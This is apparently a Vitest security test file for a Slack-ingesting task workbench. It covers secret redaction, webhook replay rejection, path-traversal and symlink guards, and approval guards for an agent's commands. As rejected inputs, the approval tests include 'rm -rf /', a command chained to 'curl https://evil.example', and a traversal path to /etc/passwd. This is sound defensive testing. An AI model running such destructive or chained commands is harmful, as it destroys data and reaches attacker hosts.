import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import { createWorkbenchApp } from '../src/server/index.js';
import { assertPathInsideAllowedRoots, PathSecurityError } from '../src/server/config.js';
import { isSafeReadOnlyReviewApproval, isSafeSlackMcpApproval } from '../src/server/services/slack-service.js';

const tempDirs: string[] = [];
const openDbs: Array<{ close: () => void }> = [];

function createTestEnv(overrides?: { webhookSecret?: string }) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'wb-sec-test-'));
  tempDirs.push(dir);
  const { app, services } = createWorkbenchApp({
    dataDir: dir,
    allowedRoots: [dir],
    webhookSecret: overrides?.webhookSecret ?? 'test-webhook-secret-xyz',
  });
  openDbs.push(services.wbDb);
  return { dir, app, services };
}

afterEach(() => {
  while (openDbs.length > 0) {
    try {
      openDbs.pop()!.close();
    } catch {
      // already closed
    }
  }
  while (tempDirs.length > 0) {
    fs.rmSync(tempDirs.pop()!, { recursive: true, force: true });
  }
});

describe('Slack Ingestion, Redaction, Profile Isolation & Security (Sec 6, 11, 19, 20 #1, #12-#16)', () => {
  it('splits multi-item direct @ message into 2 cards and filters CC/noise/greetings', async () => {
    const { services } = createTestEnv();

    const res = await services.slackService.ingestCollectorBatch({
      messages: [
        {
          workspace_id: 'W1',
          channel_id: 'C1',
          channel_type: 'channel',
          message_ts: '1700000001.000100',
          sender_id: 'U2',
          sender_name: '张三',
          text: '@me 1. 修复订单支付超时重试 Bug 2. 补充退款接口单元测试',
          permalink: 'https://example.slack.com/archives/C1/p1700000001000100',
          mentions_user: true,
        },
        {
          workspace_id: 'W1',
          channel_id: 'C1',
          channel_type: 'channel',
          message_ts: '1700000002.000100',
          sender_id: 'U3',
          sender_name: '李四',
          text: 'CC @me 同步一下本周发布排期',
          cc_only: true,
        },
        {
          workspace_id: 'W1',
          channel_id: 'C1',
          channel_type: 'channel',
          message_ts: '1700000003.000100',
          sender_id: 'U4',
          sender_name: '王五',
          text: '收到谢谢👍',
          mentions_user: true,
        },
      ],
    });

    expect(res.cards_created).toBe(2);
    expect(res.skipped).toBe(2);

    // Verify Slack cards are created directly in 'planned' with inferred priority
    const createdCards = res.created_card_ids.map((id) => services.cardService.getCard(id)!);
    expect(createdCards.every((c) => c.status === 'planned')).toBe(true);
    expect(createdCards[0].priority).toBe('P1'); // "修复订单支付超时重试 Bug" -> P1
    expect(createdCards[1].priority).toBe('P2'); // "补充退款接口单元测试" -> P2

    // Replay same batch -> 0 new cards created (idempotent)
    const replay = await services.slackService.ingestCollectorBatch({
      messages: [
        {
          workspace_id: 'W1',
          channel_id: 'C1',
          channel_type: 'channel',
          message_ts: '1700000001.000100',
          sender_id: 'U2',
          sender_name: '张三',
          text: '@me 1. 修复订单支付超时重试 Bug 2. 补充退款接口单元测试',
          mentions_user: true,
        },
      ],
    });
    expect(replay.cards_created).toBe(0);
    expect(replay.deduped).toBe(1);
    services.wbDb.close();
  });

  it('redacts secrets before model prompt and blocks prohibited channels/DMs from remote API', async () => {
    const { services } = createTestEnv();

    // Enable remote API on Slack profile with explicit policy confirmation
    services.boardService.updateModelProfile('profile-slack-default', {
      base_url: 'https://api.openai.com/v1',
      model: 'gpt-4o-mini',
      allow_remote_api: true,
      remote_policy_acknowledged: true,
      remote_data_policy_known: true,
      api_key: 'sk-fake-slack-key-000000',
    });

    // Sec 20 #13: Codex profile MUST remain untouched
    const codexProfile = services.boardService.getModelProfile('profile-codex-default')!;
    expect(codexProfile.model).toBe('o4-mini');
    expect(codexProfile.base_url).toBe('stdio://codex-app-server');

    // Block channel C-SECRET from remote API
    services.slackService.upsertRemoteRule({
      scope_type: 'channel',
      scope_id: 'C-SECRET',
      scope_label: '#secret-ops',
      allow_remote_api: false,
      reason: '包含生产敏感信息',
    });

    const receivedPrompts: string[] = [];
    const res = await services.slackService.ingestCollectorBatch({
      messages: [
        {
          workspace_id: 'W1',
          channel_id: 'C-SECRET',
          channel_type: 'channel',
          message_ts: '1700000010.000100',
          sender_id: 'U2',
          sender_name: '运维',
          text: '@me 密码:mySecretPass123 请检查生产集群',
          mentions_user: true,
        },
        {
          workspace_id: 'W1',
          channel_id: 'C-ALLOWED',
          channel_type: 'channel',
          message_ts: '1700000011.000100',
          sender_id: 'U2',
          sender_name: '研发',
          text: '@me 修复鉴权问题 token=sk-fake-test-key-000000 联系 user@example.com',
          mentions_user: true,
        },
      ],
      customSummarizer: async (redactedText) => {
        receivedPrompts.push(redactedText);
        return [
          {
            keep: true,
            item_type: 'todo',
            title: '修复鉴权问题',
            summary: '处理鉴权逻辑中的 token 校验',
            next_step: '检查中间件',
            related_refs: [],
            confidence: 0.9,
          },
        ];
      },
    });

    // Blocked channel MUST NOT reach summarizer
    expect(res.queued_local_count).toBe(1);
    expect(receivedPrompts).toHaveLength(1);
    expect(receivedPrompts[0]).not.toContain('sk-fake-test-key-000000');
    expect(receivedPrompts[0]).not.toContain('user@example.com');
    expect(receivedPrompts[0]).toContain('[REDACTED_API_KEY]');
    expect(receivedPrompts[0]).toContain('[REDACTED_EMAIL]');

    // Sec 20 #16: API key and raw secret MUST NOT appear in SQLite (checkpoint WAL first!)
    services.wbDb.db.exec('PRAGMA wal_checkpoint(TRUNCATE);');
    const rawDbText = fs.readFileSync(services.config.dbPath).toString('latin1');
    const walPath = `${services.config.dbPath}-wal`;
    const rawWalText = fs.existsSync(walPath) ? fs.readFileSync(walPath).toString('latin1') : '';
    expect(rawDbText + rawWalText).not.toContain('sk-fake-slack-key-000000');
    expect(rawDbText + rawWalText).not.toContain('mySecretPass123');
    services.wbDb.close();
  });

  it('rejects unsigned/expired/replayed webhooks and path traversal / symlink escapes', () => {
    const { dir, services } = createTestEnv();

    // Webhook checks
    const body = JSON.stringify({ messages: [] });
    const nowSec = Math.floor(Date.now() / 1000);
    const replayId = 'r-1';
    const sig = services.webhookService.signPayload(body, nowSec, replayId, 'slack');

    // Unsigned rejected
    expect(
      services.webhookService.verifyAndRecord({
        source: 'slack',
        rawBody: body,
        signature: undefined,
        timestampHeader: String(nowSec),
        replayId,
      }).ok
    ).toBe(false);

    // Expired timestamp rejected
    const expiredTs = nowSec - 600;
    const expiredSig = services.webhookService.signPayload(body, expiredTs, 'r-expired', 'slack');
    expect(
      services.webhookService.verifyAndRecord({
        source: 'slack',
        rawBody: body,
        signature: expiredSig,
        timestampHeader: String(expiredTs),
        replayId: 'r-expired',
      }).ok
    ).toBe(false);

    // Cross-source signature rejected
    expect(
      services.webhookService.verifyAndRecord({
        source: 'github',
        rawBody: body,
        signature: sig,
        timestampHeader: String(nowSec),
        replayId: 'r-cross-source',
      }).ok
    ).toBe(false);

    // Valid accepted
    expect(
      services.webhookService.verifyAndRecord({
        source: 'slack',
        rawBody: body,
        signature: sig,
        timestampHeader: String(nowSec),
        replayId,
      }).ok
    ).toBe(true);

    // Replay rejected
    expect(
      services.webhookService.verifyAndRecord({
        source: 'slack',
        rawBody: body,
        signature: sig,
        timestampHeader: String(nowSec),
        replayId,
      }).ok
    ).toBe(false);

    // Path traversal rejected
    expect(() => assertPathInsideAllowedRoots(path.join(dir, '..', '..', 'etc', 'passwd'), [dir])).toThrow(
      PathSecurityError
    );

    // Symlink escape rejected
    const escapeLink = path.join(dir, 'escape-link');
    fs.symlinkSync('/etc', escapeLink);
    expect(() => assertPathInsideAllowedRoots(path.join(escapeLink, 'hosts'), [dir])).toThrow(PathSecurityError);

    // Broken symlink escape rejected
    const brokenLink = path.join(dir, 'broken-escape-link');
    fs.symlinkSync('/etc/nonexistent-workbench-target', brokenLink);
    expect(() => assertPathInsideAllowedRoots(brokenLink, [dir])).toThrow(PathSecurityError);

    services.wbDb.close();
  });

  it('keeps stdio://codex-app-server as local_service, validates timezone, and preserves checkpoint safety & queued_local replay', async () => {
    const { services } = createTestEnv();

    // Saving Codex App Server stdio URL on slack_model_profile must stay local_service (never lock all messages in queued_local)
    const updated = services.boardService.updateModelProfile('profile-slack-default', {
      provider: 'codex-app-server',
      base_url: 'stdio://codex-app-server',
      model: 'o4-mini',
      enabled: true,
    });
    expect(updated.execution_location).toBe('local_service');

    // Invalid timezone rejected cleanly
    expect(() => services.slackService.updateScanConfig({ timezone: 'UTC+8' })).toThrow(/无效的时区/);

    // CC prefix with @me mention is filtered out even when mentions_user is true
    const ccRes = await services.slackService.ingestCollectorBatch({
      messages: [
        {
          workspace_id: 'W1',
          channel_id: 'C1',
          channel_type: 'channel',
          message_ts: '1700000100.000100',
          sender_id: 'U2',
          sender_name: '同事A',
          text: 'CC @me 本周发版日历已更新',
          mentions_user: true,
        },
      ],
    });
    expect(ccRes.cards_created).toBe(0);
    expect(ccRes.skipped).toBe(1);

    // Checkpoint must NOT advance past a failed message in the same channel
    const failBatch = await services.slackService.ingestCollectorBatch({
      messages: [
        {
          workspace_id: 'W1',
          channel_id: 'C-FAIL',
          channel_type: 'channel',
          message_ts: '1700000200.000100',
          sender_id: 'U2',
          sender_name: '张三',
          text: '@me 第一条处理失败',
          mentions_user: true,
        },
        {
          workspace_id: 'W1',
          channel_id: 'C-FAIL',
          channel_type: 'channel',
          message_ts: '1700000201.000100',
          sender_id: 'U2',
          sender_name: '张三',
          text: '@me 第二条处理成功',
          mentions_user: true,
        },
      ],
      customSummarizer: async (text) => {
        if (text.includes('第一条')) throw new Error('simulated summarizer failure');
        return [
          {
            keep: true,
            item_type: 'todo',
            title: '第二条任务',
            summary: '第二条任务摘要',
            next_step: '跟进',
            related_refs: [],
            confidence: 0.9,
          },
        ];
      },
    });
    expect(failBatch.failed).toBe(1);
    expect(failBatch.cards_created).toBe(1);
    const checkpoints = services.slackService.getScanStatus().checkpoints as Array<{ channel_id: string; last_ts: string }>;
    expect(checkpoints.find((c) => c.channel_id === 'C-FAIL')).toBeUndefined();

    // queued_local message can be reprocessed once policy permits
    services.boardService.updateModelProfile('profile-slack-default', {
      base_url: 'https://api.openai.com/v1',
      allow_remote_api: false,
    });
    const blockedRes = await services.slackService.ingestCollectorBatch({
      messages: [
        {
          workspace_id: 'W1',
          channel_id: 'C-RETRY',
          channel_type: 'channel',
          message_ts: '1700000300.000100',
          sender_id: 'U2',
          sender_name: '张三',
          text: '@me 请跟进数据库连接池告警',
          mentions_user: true,
        },
      ],
    });
    expect(blockedRes.queued_local_count).toBe(1);

    // Switch back to local Codex App Server -> replaying same message now succeeds instead of being deduped!
    services.boardService.updateModelProfile('profile-slack-default', {
      base_url: 'stdio://codex-app-server',
    });
    const retryRes = await services.slackService.ingestCollectorBatch({
      messages: [
        {
          workspace_id: 'W1',
          channel_id: 'C-RETRY',
          channel_type: 'channel',
          message_ts: '1700000300.000100',
          sender_id: 'U2',
          sender_name: '张三',
          text: '@me 请跟进数据库连接池告警',
          mentions_user: true,
        },
      ],
    });
    expect(retryRes.cards_created).toBe(1);
    expect(retryRes.deduped).toBe(0);
    services.wbDb.close();
  });

  it('auto-dispatches PR review: replies via Slack MCP on issues and moves card to pending_review with PR link on approve_ready', async () => {
    const { services } = createTestEnv();
    const sentReplies: Array<{ channel_id: string; thread_ts: string; text: string }> = [];

    // Case 1: PR has issues -> Agent replies to Slack thread & moves card to blocked
    const prIssuesUrl = 'https://github.com/org/repo/pull/412';
    const res1 = await services.slackService.ingestCollectorBatch({
      messages: [
        {
          workspace_id: 'W1',
          channel_id: 'C-PR',
          channel_type: 'channel',
          message_ts: '1700000400.000100',
          thread_ts: '1700000400.000100',
          sender_id: 'U9',
          sender_name: '王同学',
          text: `@me 帮忙 review 一下这个 PR ${prIssuesUrl}`,
          mentions_user: true,
          permalink: 'https://example.slack.com/archives/C-PR/p1700000400000100',
        },
      ],
      customPrReviewer: async () => ({
        verdict: 'changes_requested',
        summary: '发现空指针风险',
        issues: ['src/auth.ts:42 未校验 token 是否为空'],
        slack_reply: '看了下 PR #412，src/auth.ts:42 存在空指针风险，建议先补一下判空处理。',
      }),
      customSlackReplier: async (payload) => {
        sentReplies.push(payload);
        return { ok: true };
      },
    });

    expect(res1.pr_reviews_triggered).toBe(1);
    expect(res1.slack_replies_sent).toBe(1);
    expect(sentReplies).toHaveLength(1);
    expect(sentReplies[0].channel_id).toBe('C-PR');
    expect(sentReplies[0].thread_ts).toBe('1700000400.000100');
    const card1 = services.cardService.getCard(res1.created_card_ids[0])!;
    expect(card1.status).toBe('blocked');
    expect(card1.source_refs.some((s) => s.url === prIssuesUrl)).toBe(true);

    // Case 2: PR passes review -> moves card to pending_review ('待验收') with PR link for user approval, no rejection reply sent
    const prPassUrl = 'https://github.com/org/repo/pull/413';
    const res2 = await services.slackService.ingestCollectorBatch({
      messages: [
        {
          workspace_id: 'W1',
          channel_id: 'C-PR',
          channel_type: 'channel',
          message_ts: '1700000500.000100',
          sender_id: 'U9',
          sender_name: '王同学',
          text: `@me 请帮忙看下这个 PR ${prPassUrl}`,
          mentions_user: true,
        },
      ],
      customPrReviewer: async () => ({
        verdict: 'approve_ready',
        summary: '逻辑清晰、边界条件与单测完整，未发现问题。',
        issues: [],
        slack_reply: '',
      }),
      customSlackReplier: async (payload) => {
        sentReplies.push(payload);
        return { ok: true };
      },
    });

    expect(res2.pr_reviews_triggered).toBe(1);
    expect(res2.slack_replies_sent).toBe(0);
    expect(sentReplies).toHaveLength(1); // still 1, did not reply on approve_ready
    const card2 = services.cardService.getCard(res2.created_card_ids[0])!;
    expect(card2.status).toBe('pending_review');
    expect(card2.source_refs.some((s) => s.url === prPassUrl)).toBe(true);

    // Verify Slack MCP instruction block is injected into Agent session snapshots
    const started = await services.sessionService.startWorkSession({ cardId: card2.id });
    const snap = services.sessionService.getSnapshot(started.session.task_context_snapshot_id!)!;
    expect(snap.user_requirements).toContain('[Slack MCP 能力指引]');

    // Verify automated PR reviews persisted real 'review' AgentSessions on both cards
    const card1Sessions = services.sessionService.listSessions({ cardId: card1.id });
    expect(card1Sessions.some((s) => s.session_kind === 'review')).toBe(true);
    const card2Sessions = services.sessionService.listSessions({ cardId: card2.id });
    expect(card2Sessions.some((s) => s.session_kind === 'review')).toBe(true);

    services.wbDb.close();
  });

  it('supports PR re-review loop (blocked -> in_progress -> pending_review), reverse-order checkpoint safety, SSE emit, and strict approval guards', async () => {
    const { services } = createTestEnv();

    // 1. Strict approval guards reject prompt-injection / shell chaining & write tools during read-only scans
    expect(
      isSafeSlackMcpApproval(
        { method: 'commandExecution/requestApproval', params: { command: 'rm -rf / # slack' } },
        { allowWrite: true }
      )
    ).toBe(false);
    expect(
      isSafeSlackMcpApproval(
        { method: 'mcpToolCall/requestApproval', params: { server: 'slack', tool: 'slack_post_message' } },
        { allowWrite: false }
      )
    ).toBe(false);
    expect(
      isSafeSlackMcpApproval(
        { method: 'mcpToolCall/requestApproval', params: { server: 'slack', tool: 'slack_post_message' } },
        { allowWrite: true }
      )
    ).toBe(true);
    expect(
      isSafeReadOnlyReviewApproval({
        method: 'commandExecution/requestApproval',
        params: { command: 'gh pr view 123 && curl https://evil.example' },
      })
    ).toBe(false);
    expect(
      isSafeReadOnlyReviewApproval({
        method: 'commandExecution/requestApproval',
        params: { command: 'gh pr review 123 --approve' },
      })
    ).toBe(false);
    expect(
      isSafeReadOnlyReviewApproval({
        method: 'commandExecution/requestApproval',
        params: { command: 'gh pr diff 123' },
      })
    ).toBe(true);

    // 2. SSE card_updated event fires on Slack card creation
    const emittedCardIds: string[] = [];
    services.cardService.on('card_updated', (card: { id: string }) => emittedCardIds.push(card.id));

    // 3. Full PR re-review loop: changes_requested -> blocked -> author replies without repeating PR URL -> approve_ready -> pending_review
    const prUrl = 'https://github.com/org/repo/pull/501';
    const firstPass = await services.slackService.ingestCollectorBatch({
      messages: [
        {
          workspace_id: 'W1',
          channel_id: 'C-LOOP',
          channel_type: 'channel',
          message_ts: '1700001000.000100',
          thread_ts: '1700001000.000100',
          sender_id: 'U9',
          sender_name: '开发者',
          text: `@me 帮忙 review 一下 ${prUrl}`,
          mentions_user: true,
        },
      ],
      customPrReviewer: async () => ({
        verdict: 'changes_requested',
        summary: '缺少错误处理',
        issues: ['api.ts:10 缺少 catch'],
        slack_reply: 'api.ts:10 缺少 catch，麻烦补一下。',
      }),
      customSlackReplier: async () => ({ ok: true }),
    });
    const loopCardId = firstPass.created_card_ids[0];
    expect(emittedCardIds).toContain(loopCardId);
    expect(services.cardService.getCard(loopCardId)!.status).toBe('blocked');

    // Author replies in same thread WITHOUT repeating PR URL -> re-review runs and transitions blocked -> in_progress -> pending_review
    const secondPass = await services.slackService.ingestCollectorBatch({
      messages: [
        {
          workspace_id: 'W1',
          channel_id: 'C-LOOP',
          channel_type: 'channel',
          message_ts: '1700001010.000100',
          thread_ts: '1700001000.000100',
          sender_id: 'U9',
          sender_name: '开发者',
          text: '@me 已修改，请再看下',
          mentions_user: true,
          replied_to_user: true,
        },
      ],
      customPrReviewer: async () => ({
        verdict: 'approve_ready',
        summary: '错误处理已补齐，可以 Approve',
        issues: [],
        slack_reply: '',
      }),
      customSlackReplier: async () => ({ ok: true }),
    });
    expect(secondPass.pr_reviews_triggered).toBe(1);
    expect(services.cardService.getCard(loopCardId)!.status).toBe('pending_review');
    expect(services.cardService.getCard(loopCardId)!.unread).toBe(true);

    // 4. Reverse-chronological batch: newer ts=200 arrives before older failing ts=150 -> checkpoint must NOT advance
    const revBatch = await services.slackService.ingestCollectorBatch({
      messages: [
        {
          workspace_id: 'W1',
          channel_id: 'C-REV',
          channel_type: 'channel',
          message_ts: '1700002200.000100',
          sender_id: 'U2',
          sender_name: '张三',
          text: '@me 较新的正常消息',
          mentions_user: true,
        },
        {
          workspace_id: 'W1',
          channel_id: 'C-REV',
          channel_type: 'channel',
          message_ts: '1700002150.000100',
          sender_id: 'U2',
          sender_name: '张三',
          text: '@me 较旧的失败消息',
          mentions_user: true,
        },
      ],
      customSummarizer: async (text) => {
        if (text.includes('失败')) throw new Error('boom');
        return [
          {
            keep: true,
            item_type: 'todo',
            title: '较新正常任务',
            summary: '摘要',
            next_step: '跟进',
            related_refs: [],
            confidence: 0.9,
          },
        ];
      },
    });
    expect(revBatch.failed).toBe(1);
    const checkpoints = services.slackService.getScanStatus().checkpoints as Array<{ channel_id: string }>;
    expect(checkpoints.find((c) => c.channel_id === 'C-REV')).toBeUndefined();

    services.wbDb.close();
  });
});
